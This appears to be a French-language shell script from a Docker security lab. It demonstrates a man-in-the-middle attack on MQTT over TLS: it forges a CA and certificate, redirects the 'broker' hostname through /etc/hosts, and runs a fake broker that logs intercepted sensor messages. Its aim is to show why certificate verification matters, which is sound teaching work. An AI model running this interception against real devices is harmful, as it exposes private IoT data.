#!/bin/sh
# Faux broker contre TLS - a lancer depuis le conteneur attacker (profil C2)
# Usage : docker compose exec attacker sh /scripts/atk_fake_broker.sh
CA_REELLE=/certs/ca.crt
T=$(mktemp -d)
cp /etc/hosts "$T/hosts"
fin() {
  [ -n "$PID" ] && kill "$PID" 2>/dev/null
  cat "$T/hosts" > /etc/hosts
  rm -rf "$T"
}
trap fin EXIT
trap 'exit 1' INT TERM

envoyer() {  # $1 = CA utilisee par le capteur
  if timeout 5 mosquitto_pub -h broker -p 8883 --cafile "$1" \
       -t maison/salon/temperature -m '{"temp":21.5}' 2>&1
  then echo "capteur : message envoye"
  else echo "capteur : ENVOI REFUSE"
  fi
}
vu() {
  sleep 1
  if [ -s "$T/vu" ]; then echo "faux broker : A LU -> $(cat "$T/vu")"
  else echo "faux broker : n'a rien lu"; fi
  [ -s "$T/raison" ] && echo "raison du refus : $(cat "$T/raison")"
  : > "$T/vu"
  : > "$T/raison"
}

echo "=== Test 1 : vrai broker, vraie CA ==="
R=$(envoyer "$CA_REELLE"); echo "$R"
case "$R" in *REFUSE*) echo "Lancez d'abord le lab en C2 : PROFILE=c2 PORT=8883 docker compose up -d --force-recreate"; exit 1;; esac

# L'attaquant fabrique sa propre CA et un certificat au nom de "broker"
openssl req -new -x509 -days 1 -nodes -keyout "$T/ca.key" -out "$T/ca.crt" -subj "/CN=Fausse-CA" 2>/dev/null
openssl req -new -nodes -keyout "$T/b.key" -out "$T/b.csr" -subj "/CN=broker" 2>/dev/null
openssl x509 -req -in "$T/b.csr" -CA "$T/ca.crt" -CAkey "$T/ca.key" -CAcreateserial -out "$T/b.crt" -days 1 2>/dev/null

# Faux broker : accepte tout le monde et note les messages recus
: > "$T/vu"
python3 - "$T" << 'PY' &
import socket, ssl, sys
d = sys.argv[1]
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(d + "/b.crt", d + "/b.key")
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", 8883))
s.listen()

def lire(c, n):
    b = b""
    while len(b) < n:
        m = c.recv(n - len(b))
        if not m:
            raise EOFError
        b += m
    return b

while True:
    brut, _ = s.accept()
    brut.settimeout(5)
    try:
        c = ctx.wrap_socket(brut, server_side=True)
        while True:
            entete = lire(c, 1)[0]
            taille, k = 0, 0
            while True:
                o = lire(c, 1)[0]
                taille |= (o & 127) << k
                k += 7
                if o < 128:
                    break
            corps = lire(c, taille)
            if entete >> 4 == 1:            # CONNECT -> CONNACK
                c.sendall(b"\x20\x02\x00\x00")
            elif entete >> 4 == 3:          # PUBLISH (QoS 0)
                n = int.from_bytes(corps[:2], "big")
                with open(d + "/vu", "a") as f:
                    f.write(corps[2:2 + n].decode() + " " + corps[2 + n:].decode() + "\n")
    except ssl.SSLError as e:
        with open(d + "/raison", "a") as f:
            f.write(str(e.reason) + "\n")
    except (OSError, EOFError):
        pass
    finally:
        brut.close()
PY
PID=$!
sleep 1

# Le capteur est trompe : "broker" mene maintenant chez l'attaquant
{ echo "127.0.0.1 broker"; grep -v '[[:space:]]broker$' "$T/hosts"; } > /etc/hosts
if [ "$(getent ahostsv4 broker | awk 'NR==1{print $1}')" != "127.0.0.1" ] || ! kill -0 "$PID" 2>/dev/null; then
  echo "ERREUR : le faux broker n'est pas en place"; exit 1
fi

echo ""
echo "=== Test 2 : FAUX broker, le capteur verifie avec la vraie CA ==="
envoyer "$CA_REELLE"
vu

echo ""
echo "=== Test 3 : FAUX broker, le capteur fait confiance a la mauvaise CA ==="
envoyer "$T/ca.crt"
vu